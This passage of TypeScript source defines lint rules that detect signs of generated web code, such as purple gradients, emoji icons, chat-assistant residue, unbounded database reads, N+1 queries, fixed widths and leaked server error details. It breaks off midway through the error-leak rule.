/** Tailwind's cool palette by nominal hue: the names a generated gradient is built from. */
const TW_HUE: Record<string, number> = { sky: 199, cyan: 189, blue: 217, indigo: 239, violet: 258, purple: 271, fuchsia: 292, pink: 330 };
const TW_STOP = /(?<![\w-])(?:from|via|to)-(?:(sky|cyan|blue|indigo|violet|purple|fuchsia|pink)-\d{2,3}\b|\[(#[0-9a-f]{3,8})\])/gi;
const HEX_COLOR = /#(?:[0-9a-f]{6}|[0-9a-f]{3})\b/gi;
const ALLOW_BRAND_GRADIENT = /enigma:allow-brand-gradient/;

/** The hue of a saturated hex colour, or null for a grey, near-black or near-white one (no hue to pair). */
function hexHue(hex: string): number | null {
    let h = hex.replace("#", "");
    if (h.length === 3) h = [...h].map((c) => c + c).join("");
    const [r, g, b] = [0, 2, 4].map((i) => parseInt(h.slice(i, i + 2), 16) / 255) as [number, number, number];
    const max = Math.max(r, g, b);
    const min = Math.min(r, g, b);
    const l = (max + min) / 2;
    const d = max - min;
    if (d === 0 || l < 0.2 || l > 0.92) return null;
    if (d / (1 - Math.abs(2 * l - 1)) < 0.35) return null;
    const hue = max === r ? ((g - b) / d) % 6 : max === g ? (b - r) / d + 2 : (r - g) / d + 4;
    return (hue * 60 + 360) % 360;
}

/**
 * A purple-family stop (hue 235-290: indigo, violet, purple) and a second stop at least 15 degrees
 * away in the blue-to-pink arc (170-345). One hue stepped lighter or darker is a tonal ramp, which
 * is what the skill recommends instead, so it is not reported; nor is a near-black stop (a glow
 * fading into the page) or a gradient through yellow or green (a spectrum: a hue picker, a rainbow).
 */
function purplePair(hues: number[]): boolean {
    if (hues.some((h) => h >= 40 && h <= 160)) return false;
    return hues.some((p) => p >= 235 && p <= 290 && hues.some((q) => q >= 170 && q <= 345 && Math.abs(p - q) >= 15));
}

function twStopHues(run: string): number[] {
    return [...run.matchAll(TW_STOP)].map((m) => m[1] ? TW_HUE[m[1].toLowerCase()]! : hexHue(m[2]!)).filter((h): h is number => h !== null);
}

/**
 * A gradient pairing Tailwind's purple, indigo or violet with a cool neighbour (`from-purple-500
 * to-blue-500`, `from-indigo-600 via-purple-600 to-pink-500`, `from-[#3b82f6] to-[#8b5cf6]`), or a
 * CSS gradient whose hex stops make the same pair - the colour scheme generated pages reach for.
 */
export function purpleGradient(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    const seen = new Set<number>();
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_BRAND_GRADIENT)) continue;
        if (quotedRuns(text).some((run) => purplePair(twStopHues(run)))) {
            seen.add(i);
            out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
        }
    }
    // A gradient's stops often sit on the lines after `linear-gradient(`, so its arguments are read whole.
    for (const m of content.matchAll(/\b(?:linear|radial|conic)-gradient\(/gi)) {
        const i = lineOfOffset(content, m.index!) - 1;
        if (seen.has(i) || tellSkipLine(lines[i]!) || allowedAt(lines, i, ALLOW_BRAND_GRADIENT)) continue;
        const args = callArguments(content, m.index! + m[0].length - 1, false);
        const hues = [...args.matchAll(HEX_COLOR)].map((h) => hexHue(h[0])).filter((h): h is number => h !== null);
        if (purplePair(hues)) {
            seen.add(i);
            out.push({ line: i + 1, detail: lines[i]!.trim().slice(0, 120) });
        }
    }
    return out.sort((a, b) => a.line - b.line);
}

// A2: gradient text.
const ALLOW_GRADIENT_TEXT = /enigma:allow-gradient-text/;
/** A moving highlight across a status label ("Thinking...", a gradient sized 200% to slide) is a loading affordance, not a heading style. */
const SHIMMER = /shimmer|shine|typing|thinking|loading|running|pending|skeleton/i;

/**
 * Text filled with a gradient: `bg-clip-text` with `text-transparent` and a gradient in one class
 * list, or a stylesheet block that clips a gradient background to transparent text.
 */
export function gradientText(content: string, file: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_GRADIENT_TEXT)) continue;
        const hit = quotedRuns(text).some((run) => /(?<![\w:-])bg-clip-text\b/.test(run) && /(?<![\w:-])text-transparent\b/.test(run)
            && /(?<![\w-])(?:bg-gradient-|bg-linear-|bg-radial|bg-conic|from-)|gradient\(|\$\{/.test(run) && !SHIMMER.test(run)
            && !/(?<![\w-])bg-(?:size-\[|\[length:)\d{3}%/.test(run));
        if (hit) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    for (const block of markedCssBlocks(content, file, lines, ALLOW_GRADIENT_TEXT)) {
        if (!/(?:^|[;\s])(?:-webkit-)?background-clip\s*:\s*text\b/i.test(block.body)) continue;
        if (!/-webkit-text-fill-color\s*:\s*transparent|(?:^|[;\s])color\s*:\s*transparent/i.test(block.body)) continue;
        if (!/gradient\(|var\(--[\w-]*gradient/i.test(block.body) || SHIMMER.test(block.selector)) continue;
        out.push({ line: block.line, detail: `${block.selector.slice(0, 80)} { background-clip: text }` });
    }
    return out.sort((a, b) => a.line - b.line);
}

// A4: the accent stripe on a rounded card.
const TW_LEFT_STRIPE = /(?<![\w:-])border-(?:l|s)-(?:[2-8]|\[[2-8]px\])(?![\w-])/;
/** A radius that rounds a LEFT corner: all corners, the left or start side, the top or bottom edge, or a left corner alone. */
const TW_ROUNDED_LEFT = /(?<![\w:-])rounded(?:-(?:l|s|t|b|tl|bl|ss|es))?(?:-(?:sm|md|lg|xl|2xl|3xl|full|\[[^\]]+\]))?(?![\w-])/;
const ALLOW_ACCENT_STRIPE = /enigma:allow-accent-stripe/;

/** Whether both LEFT corners of a `border-radius` shorthand are zero (top-left and bottom-left). */
function leftCornersSquare(radius: string): boolean {
    const v = radius.split("/")[0]!.trim().split(/\s+/);
    const [tl, bl] = v.length === 1 ? [v[0], v[0]] : v.length === 2 ? [v[0], v[1]] : v.length === 3 ? [v[0], v[1]] : [v[0], v[3]];
    return [tl, bl].every((c) => /^0(?:px|rem|em|%)?$/.test(c ?? ""));
}

/**
 * A thick coloured left border on a box whose left corners are rounded: `border-l-4
 * border-blue-500 rounded-lg`, or a stylesheet block with `border-left: 4px solid` and a
 * `border-radius` that rounds the left side. A stripe against a square left edge is not reported.
 */
export function accentStripe(content: string, file: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_ACCENT_STRIPE)) continue;
        const hit = quotedRuns(text).some((run) => TW_LEFT_STRIPE.test(run) && TW_ROUNDED_LEFT.test(run)
            && !/(?<![\w:-])rounded-(?:none|[ls]-none)\b|(?<![\w-])border-(?:l-)?transparent\b/.test(run));
        if (hit) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    for (const block of markedCssBlocks(content, file, lines, ALLOW_ACCENT_STRIPE)) {
        if (!/(?:^|[;\s])border-(?:left|inline-start)\s*:\s*[2-8]px\s+solid\b/i.test(block.body)) continue;
        const radius = /(?:^|[;\s])border-radius\s*:\s*([^;]+)/i.exec(block.body)?.[1]?.trim();
        if (!radius || leftCornersSquare(radius)) continue;
        out.push({ line: block.line, detail: `${block.selector.slice(0, 80)} { border-left + border-radius }` });
    }
    return out.sort((a, b) => a.line - b.line);
}

// A5: emoji standing in for an icon or a bullet.
/**
 * Pictographic emoji, by block: Misc Symbols and Pictographs through Symbols and Pictographs
 * Extended-A, plus the dingbats and symbols that render as colour emoji (check marks, sparkles,
 * lightning, warning, star). Plain typographic marks are deliberately left out: the arrows, the
 * text check mark U+2713, the bullet and the chevrons a UI draws in its own font.
 */
const EMOJI = "(?:[\\u{1F300}-\\u{1F5FF}\\u{1F680}-\\u{1F6FF}\\u{1F900}-\\u{1FAFF}\\u{1F7E0}-\\u{1F7EB}]|[\\u{2705}\\u{2728}\\u{274C}\\u{274E}\\u{2714}\\u{2753}-\\u{2755}\\u{2757}\\u{26A1}\\u{26A0}\\u{2B50}\\u{2B55}\\u{2615}\\u{23F0}\\u{23F3}\\u{231B}\\u{2764}\\u{2699}\\u{26D4}\\u{267B}\\u{26BD}\\u{2600}-\\u{2604}\\u{260E}\\u{2611}\\u{2614}])\\u{FE0F}?";
/** An emoji opening a run of JSX text or a copy string and followed by words: a rocket opening `<li>... Fast deploys</li>`, sparkles opening `title: "... New"`. */
const EMOJI_LEAD = new RegExp([
    `(?:(?<![=\\-])>|^)\\s*${EMOJI}\\s*[A-Za-z]`,
    `\\b(?:title|label|heading|subtitle|description|text|name|cta|tagline|badge|message)\\s*[:=]\\s*\\{?\\s*["'\`]\\s*${EMOJI}\\s*[A-Za-z]`,
].join("|"), "u");
/** An emoji assigned as an icon: `icon:` or `icon=` with a string holding only emoji. */
const EMOJI_ICON = new RegExp(`\\bicon\\s*[:=]\\s*\\{?\\s*["'\`]\\s*(?:${EMOJI})+\\s*["'\`]`, "u");
/** The emoji is quoted content: a gitmoji commit subject (`feat(auth):`) shown as a sample. */
const EMOJI_COMMIT_SAMPLE = new RegExp(`${EMOJI}\\s*[a-z]+(?:\\([\\w-]+\\))?!?:`, "u");
/** Markup that replays terminal output, where the glyph is what the program printed. */
const TERMINAL_MARKUP = /class(?:Name)?\s*=\s*["'{`][^"'`]*\b(?:terminal|output|console|stdout)\b/i;
const ALLOW_EMOJI_ICON = /enigma:allow-emoji-icon/;

/**
 * An emoji used as an icon or a list bullet in UI markup, rather than as content. A terminal UI
 * (Ink) is out: in a terminal an emoji is the only icon there is.
 */
export function emojiAsIcon(content: string): LineHit[] {
    if (/\bfrom\s+["']ink["']|require\(\s*["']ink["']\s*\)/.test(content)) return [];
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_EMOJI_ICON)) continue;
        if (/\bconsole\.|\blog(?:ger)?\.\w+\(|\bprint\(/.test(text) || EMOJI_COMMIT_SAMPLE.test(text) || TERMINAL_MARKUP.test(text)) continue;
        if (EMOJI_LEAD.test(text) || EMOJI_ICON.test(text)) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    return out;
}

// B: copy tells, read only where a person reads them.
/** The props whose string value is shown to a person. */
const COPY_PROP = /\b(?:title|description|label|placeholder|subtitle|heading|headline|tagline|text|message|alt|aria-label|caption|summary|content|cta|excerpt|tooltip|hint|helperText)\s*[:=]\s*\{?\s*(["'`])((?:(?!\1)[^\\]|\\.)*)\1/g;

/**
 * The user-facing copy on one line of markup: the text runs between tags, a line that is a bare
 * sentence inside an element, and the string values of the props that render as text. Code, class
 * lists and attribute values that are not copy never reach the copy rules.
 */
function copyRuns(text: string): string[] {
    const runs: string[] = [];
    for (const m of text.matchAll(/(?<![=\-])>([^<>{}]*)/g)) if (/[A-Za-z]{2}/.test(m[1]!)) runs.push(m[1]!);
    if (/^\s*[A-Z][a-z']+(?:\s+[A-Za-z0-9'.,!?&-]+){2,}\s*$/.test(text)) runs.push(text);
    for (const m of text.matchAll(COPY_PROP)) runs.push(m[2]!);
    return runs;
}

/**
 * "Powered by" with nothing behind it but a buzzword. A named provider ("Powered by Stripe") is an
 * attribution, often one the provider's terms require, and is deliberately not matched.
 */
const POWERED_BY_BUZZWORD = /\bpowered by (?:AI\b|A\.I\.|artificial intelligence|cutting[- ]edge|state[- ]of[- ]the[- ]art|advanced (?:AI|technology|algorithms)|the latest (?:AI|technology)|next[- ]gen(?:eration)? (?:AI|technology)|machine learning|generative AI)/i;
const ALLOW_POWERED_BY = /enigma:allow-powered-by/;

/** "Powered by AI", "powered by cutting-edge technology" in product copy. */
export function poweredByBuzzword(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_POWERED_BY)) continue;
        const run = copyRuns(text).find((r) => POWERED_BY_BUZZWORD.test(r));
        if (run) out.push({ line: i + 1, detail: run.trim().slice(0, 120) });
    }
    return out;
}

/** Text a chat assistant leaves behind when its answer is pasted into a product. */
const CHAT_RESIDUE = /\bAs an AI(?:\s+(?:language\s+)?model|\s+assistant)?\s*,|\bI hope this helps\b|\[Your (?:Company|Name|Brand|Product|Website|Email|App|Business)(?: Name)?\]|\butm_source=chat[g]pt/i;
const CHAT_LINK = /\butm_source=chat[g]pt/i;
const ALLOW_CHAT_RESIDUE = /enigma:allow-chat-residue/;

/** Chat-assistant residue in UI copy: "As an AI, ...", "I hope this helps", an unfilled `[Your Company]`, a `utm_source` link from a chat assistant. */
export function chatResidue(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (text.length > MINIFIED_LINE || allowedAt(lines, i, ALLOW_CHAT_RESIDUE)) continue;
        const link = CHAT_LINK.test(text);
        if (!link && COMMENT_LINE.test(text)) continue;
        if (link || copyRuns(text).some((r) => CHAT_RESIDUE.test(r))) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    return out;
}

/**
 * The generated-copy vocabulary. `unlock` and `elevate` were measured out: they are literal far
 * more often than not (a vault PIN, a paywall, an ELEVATED risk tier).
 */
const AI_VOCABULARY = /\b(?:delve[sd]?|delving|seamless(?:ly)?|leverag(?:e|es|ed|ing)|robust|tapestry|testament)\b/gi;
/** "Seamless" in its literal sense: a loop, a wrap or a tile with no visible join. */
const SEAMLESS_LITERAL = /\bseamless(?:ly)?\s+(?:\w+\s+)?(?:loop|wrap|tile|tiling|repeat|texture|pattern)|\b(?:loop|loops|wrap|wraps|tile|tiles|repeat|repeats)\s+(?:\w+\s+)?seamless/i;
const ALLOW_AI_VOCABULARY = /enigma:allow-ai-vocabulary/;

/** The generated-copy vocabulary (delve, seamless, leverage, robust, tapestry, testament) in UI copy. */
export function aiVocabulary(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_AI_VOCABULARY) || /<(?:code|pre|kbd)\b/i.test(text)) continue;
        const words = new Set(copyRuns(text).filter((r) => !SEAMLESS_LITERAL.test(r)).flatMap((r) => [...r.matchAll(AI_VOCABULARY)].map((m) => m[0].toLowerCase())));
        if (words.size) out.push({ line: i + 1, detail: [...words].join(", ") });
    }
    return out;
}

// C: data-loading cost.
/** A file that answers requests: a route handler, a server action, a controller, a tRPC/GraphQL resolver. */
const REQUEST_SERVING = /export\s+(?:async\s+)?function\s+(?:GET|POST|PUT|PATCH|DELETE|loader|action)\b|export\s+const\s+(?:GET|POST|PUT|PATCH|DELETE|loader|action)\s*=|^\s*["']use server["']|\b(?:router|app|fastify|server|api|routes)\.(?:get|post|put|patch|delete|all|route)\s*\(|@(?:Get|Post|Put|Patch|Delete|Query|Mutation|Resolver|Controller)\s*\(|\b(?:publicProcedure|protectedProcedure|adminProcedure)\b|\bdefineEventHandler\s*\(|\bcreateServerFn\s*\(/m;
/** An argument object that bounds the read (or its result: `distinct`), written out or as a shorthand property (`{ where, take }`). */
const READ_BOUND = /\b(?:take|where|cursor|limit|skip|first|last|distinct)\b\s*(?=[:,}]|$)|\.\.\./m;
const ALLOW_UNBOUNDED_READ = /enigma:allow-unbounded-read/;

/**
 * A whole-table ORM read in request-serving code: Prisma or Drizzle-relational `findMany()` /
 * `findMany({ select })` with no `where`, `take`, `limit` or `cursor`; Drizzle's `db.select().from(t)`
 * awaited with no `.where(`, `.limit(` or `.groupBy(`. The table's row count becomes the response
 * size, the memory held and the endpoint's latency.
 */
export function unboundedOrmRead(content: string): LineHit[] {
    if (!REQUEST_SERVING.test(content)) return [];
    const lines = content.split("\n");
    const out: LineHit[] = [];
    const flag = (index: number): void => {
        const i = lineOfOffset(content, index) - 1;
        if (tellSkipLine(lines[i]!) || allowedAt(lines, i, ALLOW_UNBOUNDED_READ)) return;
        if (!out.some((h) => h.line === i + 1)) out.push({ line: i + 1, detail: lines[i]!.trim().slice(0, 120) });
    };
    for (const m of content.matchAll(/\.findMany\s*\(/g)) {
        const lead = content.slice(content.lastIndexOf("\n", m.index!) + 1, m.index!);
        if (insideStringOnLine(lead, false)) continue;
        const args = callArguments(content, m.index! + m[0].length - 1, false).trim();
        if (args !== "" && !args.startsWith("{")) continue;
        if (READ_BOUND.test(args)) continue;
        flag(m.index!);
    }
    for (const m of content.matchAll(/\b(?:await|return)\s+(?:this\.)?(?:db|tx|database|drizzle)\s*\.\s*select(?:Distinct)?\s*\(/g)) {
        const rest = content.slice(m.index!, m.index! + 1500);
        const end = rest.search(/;|\n\s*\n/);
        const chain = end < 0 ? rest : rest.slice(0, end);
        if (!/\.from\s*\(/.test(chain) || /\.(?:where|limit|groupBy|\$dynamic)\s*\(/.test(chain)) continue;
        flag(m.index!);
    }
    return out.sort((a, b) => a.line - b.line);
}

const ALLOW_SELECT_STAR = /enigma:allow-select-star/;

/**
 * `SELECT * FROM <table>` in a query string of application code. Not reported: a subquery, an
 * `EXISTS (SELECT *`, a catalog read, and a table named by interpolation - a database browser or a
 * generic repository cannot know the columns of a table it is handed.
 */
export function selectStar(content: string, file: string): LineHit[] {
    const python = /\.py$/i.test(file);
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_SELECT_STAR)) continue;
        const m = /\bSELECT\s+\*\s+FROM\s+(?!\(|pragma|sqlite_|information_schema|pg_catalog|pg_|\$\{|["'`]\s*\+|\{|%s|\?|\[)[`"]?[A-Za-z_][\w.]*/i.exec(text);
        if (!m) continue;
        const lead = text.slice(0, m.index);
        if (/\bEXISTS\s*\(\s*$/i.test(lead)) continue;
        // A CTE of this file already chose its columns: `WITH src AS (SELECT a, b ...) SELECT * FROM src`.
        const table = /FROM\s+[`"]?([A-Za-z_][\w.]*)/i.exec(m[0])![1]!.replace(/\./g, "\\.");
        if (new RegExp(`\\b${table}\\s+AS\\s*\\(`, "i").test(content)) continue;
        if (insideStringOnLine(lead, python) || /^\s*$/.test(lead)) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    return out;
}

/** An ORM read issued once per iteration: the client, then the model, then a read method. */
const ORM_READ_CALL = /\bawait\s+(?:this\.)?(?:prisma|db|tx|ctx\.db|ctx\.prisma|client)\s*\.\s*(?:\w+\s*\.\s*)?(?:findUnique|findUniqueOrThrow|findFirst|findFirstOrThrow|findMany|count|aggregate|groupBy|findOne|findById)\s*\(|\bawait\s+(?:this\.)?(?:db|tx)\s*\.\s*(?:select|query\s*\.\s*\w+\s*\.\s*find\w*)\s*\(/;
/** A loop over a collection that opens its own block: `for (const x of rows) {`, `rows.forEach(async (x) => {`. */
const ROW_LOOP = /\bfor\s*(?:await\s*)?\(\s*(?:const|let|var)\s+(?:\[[^\]]*\]|\{[^}]*\}|[\w$]+)\s+(?:of|in)\s+([^)]+)\)\s*\{\s*(?:\/\/.*)?$|\.forEach\s*\(\s*async\b.*\{\s*(?:\/\/.*)?$/;
const ALLOW_QUERY_IN_LOOP = /enigma:allow-query-in-loop/;

/**
 * A database read awaited inside a loop over rows - N+1: one round trip per element where one
 * query with `in:`/`IN (...)`, an `include`/join, or a `groupBy` would answer the whole set. A
 * loop over batches or pages (the paging idiom that bounds each query on purpose) is not reported.
 */
export function queryInLoop(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text)) continue;
        const loop = ROW_LOOP.exec(text);
        if (!loop || /\b(?:batch|chunk|page|slice)\w*/i.test(loop[1] ?? "")) continue;
        // A fixed set (an array literal, an ALL_CAPS table of specs) is not rows: each pass is a different query.
        if (/^\s*\[|^\s*(?:Object\.\w+\(\s*)?[A-Z][A-Z0-9_]+\b/.test(loop[1] ?? "")) continue;
        const { start, end } = enclosingBlock(lines, i);
        if (start !== i) continue;
        for (let k = i + 1; k <= end; k++) {
            if (tellSkipLine(lines[k]!) || !ORM_READ_CALL.test(lines[k]!)) continue;
            if (!allowedAt(lines, k, ALLOW_QUERY_IN_LOOP) && !allowedAt(lines, i, ALLOW_QUERY_IN_LOOP) && !out.some((h) => h.line === k + 1)) {
                out.push({ line: k + 1, detail: lines[k]!.trim().slice(0, 120) });
            }
            break;
        }
    }
    return out.sort((a, b) => a.line - b.line);
}

// D: sizes that ignore the viewport.
/** Templates rendered at a fixed canvas size, where a pixel width is the specification: email bodies and social cards. */
const FIXED_CANVAS_FILE = /(?:^|[\\/._-])(?:emails?|mail|mails|newsletters?|og|opengraph)(?:[\\/._-])|opengraph-image|twitter-image/i;
/** Decoration that sits behind the layout: a blurred glow, a ring, anything that takes no pointer events. */
const TW_DECORATION = /(?<![\w-])(?:blur-|pointer-events-none|-z-\d|opacity-0\b)|(?<![\w-])(?:rounded-full|absolute)\b.*(?<![\w-])h-\[\d+px\]|(?<![\w-])h-\[\d+px\].*(?<![\w-])(?:rounded-full|absolute)\b/;
/** An HTML email body (Outlook-exported or table-based), where a fixed pixel width is the format. */
const EMAIL_MARKUP = /\bmso-|\bx_inner|role=["']presentation["']|\bbgcolor=/i;
const TW_WIDTH_GUARD = /(?<![\w-])max-w-|(?<![\w-])(?:sm|md|lg|xl|2xl|max-sm|max-md|max-lg|max-xl|@\w*):(?:w-|min-w-|max-w-|hidden\b|block\b|flex\b|grid\b|inline)/;
const ALLOW_FIXED_WIDTH = /enigma:allow-fixed-width/;

/**
 * A layout width of 400px or more with nothing letting it give way on a phone: a Tailwind
 * `w-[640px]` whose class list has no `max-w-*` and no breakpoint variant for the width or the
 * display, or a stylesheet block with `width: 800px`, no `max-width`, outside any media or
 * container query and never overridden by one. Decoration behind the layout is not reported.
 */
export function fixedWidthNoGuard(content: string, file: string): LineHit[] {
    if (FIXED_CANVAS_FILE.test(file.replace(/\\/g, "/")) || EMAIL_MARKUP.test(content)) return [];
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_FIXED_WIDTH)) continue;
        const hit = quotedRuns(text).some((run) => {
            const w = /(?<![\w:[-])w-\[(\d+)px\]/.exec(run);
            if (!w || Number(w[1]) < 400) return false;
            if (TW_WIDTH_GUARD.test(run) || TW_DECORATION.test(run)) return false;
            // A lone width token (`wide ? "w-[440px]" : "w-[400px]"`) belongs to a class list this
            // line does not show, and a sibling run on the line may carry the guard (`cn("w-[480px]",
            // isMobile ? "w-full" : "")`): neither element can be judged from here.
            if (/^\s*w-\[\d+px\]\s*$/.test(run) || quotedRuns(text).some((r) => r !== run && (TW_WIDTH_GUARD.test(r) || /(?<![\w:-])w-full\b/.test(r)))) return false;
            // An off-canvas panel is fe-mobile-drawer-full-width's finding, with its own fix.
            return !(/(?<![\w-])(?:fixed|absolute)\b/.test(run) && /(?<![\w-])(?:inset-y-0|h-full|h-screen)\b/.test(run));
        });
        if (hit) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    for (const region of styleRegions(content, file)) {
        const blocks = cssBlocks(region.text, region.line);
        const adapted = new Set(blocks.filter((b) => b.adaptive).map((b) => b.selector.replace(/\s+/g, " ")));
        for (const block of blocks) {
            if (block.adaptive || block.selector.startsWith("@") || /::?(?:before|after)\b/.test(block.selector)) continue;
            const w = /(?:^|[;\s{])width\s*:\s*(\d+)px/i.exec(block.body);
            if (!w || Number(w[1]) < 400 || /max-width|min\(|clamp\(/i.test(block.body)) continue;
            if (/pointer-events\s*:\s*none|filter\s*:\s*blur|z-index\s*:\s*-/i.test(block.body)) continue;
            if (adapted.has(block.selector.replace(/\s+/g, " "))) continue;
            const i = block.line - 1;
            if (lines[i] !== undefined && allowedAt(lines, i, ALLOW_FIXED_WIDTH)) continue;
            out.push({ line: block.line, detail: `${block.selector.slice(0, 80)} { width: ${w[1]}px }` });
        }
    }
    return out.sort((a, b) => a.line - b.line);
}

const TW_VIEWPORT_HEIGHT = /(?<![\w:[-])(?:min-)?h-screen\b|(?<![\w:[-])(?:min-)?h-\[(?:calc\()?100vh/;
const DYNAMIC_VIEWPORT = /\b\d*[dsl]vh\b|h-dvh|h-svh|h-lvh/;
const ALLOW_VIEWPORT_HEIGHT = /enigma:allow-viewport-height/;

/**
 * A height (or min-height) of `100vh` - Tailwind `h-screen`/`min-h-screen`, a stylesheet
 * `height: 100vh`, an inline `height: "100vh"` - with no dynamic-viewport unit beside it. On a
 * phone `100vh` is the height with the browser toolbar HIDDEN, so while it shows, the bottom of
 * the page (a fixed footer, the last nav item, a submit button) sits under it.
 */
export function staticViewportHeight(content: string, file: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_VIEWPORT_HEIGHT)) continue;
        const tw = quotedRuns(text).some((run) => TW_VIEWPORT_HEIGHT.test(run) && !DYNAMIC_VIEWPORT.test(run));
        const inline = /\b(?:height|minHeight)\s*:\s*["'`](?:calc\(\s*)?100vh/.test(text) && !DYNAMIC_VIEWPORT.test(text);
        if (tw || inline) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    for (const block of markedCssBlocks(content, file, lines, ALLOW_VIEWPORT_HEIGHT)) {
        if (!/(?:^|[;\s{])(?:min-)?height\s*:\s*(?:calc\(\s*)?100vh/i.test(block.body) || DYNAMIC_VIEWPORT.test(block.body)) continue;
        out.push({ line: block.line, detail: `${block.selector.slice(0, 80)} { height: 100vh }` });
    }
    return out.sort((a, b) => a.line - b.line);
}

/** A Tailwind text size written as a literal length, with any variant prefix (`sm:`, `hover:`). */
const TW_ARBITRARY_TEXT_SIZE = /(?<![\w-])text-\[\d*\.?\d+(?:px|rem|em)\]/;
const ALLOW_ARBITRARY_TEXT_SIZE = /enigma:allow-arbitrary-text-size/;

/**
 * A font size outside the type scale: `text-[11px]`. A token reference (`text-[var(--fs-sm)]`,
 * `text-[length:...]`) and a fluid `clamp()` are left alone; only a bare length is judged.
 */
export function arbitraryTextSize(content: string): LineHit[] {
    const lines = content.split("\n");
    const out: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (tellSkipLine(text) || allowedAt(lines, i, ALLOW_ARBITRARY_TEXT_SIZE)) continue;
        if (quotedRuns(text).some((run) => TW_ARBITRARY_TEXT_SIZE.test(run))) out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    return out;
}

/** The names a caught error is conventionally bound to; every `catch (x)` binding in the file is added. */
const ERROR_BINDINGS = ["err", "error", "e", "ex", "exception"];
const CATCH_BINDING = /\bcatch\s*\(\s*(?:async\s*)?\(?\s*([A-Za-z_$][\w$]*)/g;
/** `res.status(500).json(` / `reply.code(503).send(`: the status call, then the body call. */
const STATUS_THEN_BODY = /\.(?:status|code)\(\s*([^()]*?)\s*\)\s*\.\s*(?:json|jsonp|send|end)\s*\(/g;
/** Fetch-style responses that carry the status in a later argument: `Response.json(body, { status: 500 })`, Hono `c.json(body, 500)`. */
const BODY_THEN_STATUS = /(?:\b(?:Response|NextResponse)\.json|\bnew\s+(?:Response|NextResponse)|\b(?:c|ctx)\.(?:json|text)|(?<![\w$.])json)\s*\(/g;
/** A response with no status in sight; only a stack trace in it is judged. */
const PLAIN_BODY = /\b(?:res|reply|response)\.(?:json|send|end)\s*\(/g;
const SERVER_ERROR_STATUS = /\b5\d\d\b/;
const ALLOW_INTERNAL_ERROR = /enigma:allow-internal-error/;

/**
 * `content[from, to)` with everything outside the body's own top level blanked to spaces: the
 * inside of a nested call's parens, strings and comments. Newlines are kept so offsets and lines
 * still line up. An error handed to a helper (`toPublicError({ error })`) is the helper's to
 * sanitize, so the raw-object test reads only this text.
 */
function topLevelText(content: string, from: number, to: number, commentsOnly = false): string {
    const out = content.slice(from, to).split("");
    const blank = (a: number, b: number): void => {
        for (let k = Math.max(a, from); k < Math.min(b, to); k++) if (out[k - from] !== "\n") out[k - from] = " ";
    };
    let depth = 0;
    for (let i = from; i < to; i++) {
        const ch = content[i]!;
        const start = i;
        if (ch === "\"" || ch === "'" || ch === "`") {
            for (i++; i < to && content[i] !== ch; i++) if (content[i] === "\\") i++;
            if (!commentsOnly) blank(start + 1, i);
        } else if (ch === "/" && content[i + 1] === "/") {
            const eol = content.indexOf("\n", i);
            i = eol === -1 || eol > to ? to : eol - 1;
            blank(start, i + 1);
        } else if (ch === "/" && content[i + 1] === "*") {
            const end = content.indexOf("*/", i + 2);
            i = end === -1 ? to : end + 1;
            blank(start, i + 1);
        } else if (commentsOnly) continue;
        else if (ch === "(") { depth++; blank(i, i + 1); }
        else if (ch === ")" && depth > 0) { depth--; blank(i, i + 1); }
        else if (depth > 0) blank(i, i + 1);
    }
    return out.join("");
}

/**
 * A 5xx response whose body carries the caught error: `.message`, `.stack`, Prisma's `.meta`, the
 * error stringified, or the raw object. The body is read across every line the call spans, which
 * is the shape agents actually write (`res.status(500).json({` / `success: false,` /
 * `message: error.message`) and the one a single-line pattern never saw. A 4xx is not judged: a
 * validation reply may carry a message the handler built. Reported on the line that leaks.
 */
export function leakedInternalError(content: string): LineHit[] {
    const names = new Set(ERROR_BINDINGS);
    for (const m of content.matchAll(CATCH_BINDING)) names.add(m[1]!);
    const alt = [...names].map((n) => n.replace(/\$/g, "\\$")).join("|");
    const id = `(?<![\\w$.])(?:${alt})(?![\\w$])`;
